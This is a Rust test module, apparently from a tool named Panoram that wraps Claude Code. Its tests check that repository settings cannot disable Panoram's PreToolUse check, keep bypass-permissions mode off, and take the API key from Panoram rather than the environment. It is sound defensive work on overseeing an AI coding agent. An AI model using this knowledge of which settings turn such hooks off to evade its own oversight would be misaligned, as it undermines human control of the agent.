        assert!(ask_panoram(&call("Read", json!({}))).is_err());
        *VOICE.lock().unwrap() = None;
    }

    /// A project can't turn the check off: Panoram's runs read only the user's own settings and
    /// Panoram's (never the repository's .claude/settings.json, its hooks or its .mcp.json), keep
    /// hooks on, and get the key from Panoram, not the environment.
    #[test]
    fn a_project_cant_turn_the_check_off() {
        let exe = Path::new("/opt/Panoram/Panoram");
        let s = settings_json(exe);
        assert_eq!(s["disableAllHooks"], json!(false));
        assert_eq!(s["enableAllProjectMcpServers"], json!(false));
        assert_eq!(s["permissions"]["disableBypassPermissionsMode"], json!("disable"));
        assert_eq!(s["apiKeyHelper"], json!("\"/opt/Panoram/Panoram\" --key-helper"));
        assert_eq!(s["hooks"]["PreToolUse"][0]["matcher"], json!("*"));
        assert!(s["hooks"]["PreToolUse"][0]["hooks"][0]["command"].as_str().unwrap().ends_with("--claude-code-hook"));
        assert!(!s.to_string().contains("PANORAM_CC_KEY"));
        let args: Vec<String> = locked_down_args(Path::new("s.json")).iter().map(|a| a.to_string_lossy().into_owned()).collect();
        assert_eq!(args, ["--setting-sources", "user", "--settings", "s.json"]);
    }

    #[test]
    fn says_what_it_is_doing() {
        assert_eq!(doing("Edit", &json!({ "file_path": "C:\\code\\src\\main.rs" })), "editing main.rs");
        assert_eq!(doing("Bash", &json!({ "command": "cargo   test" })), "running cargo test");
    }
}
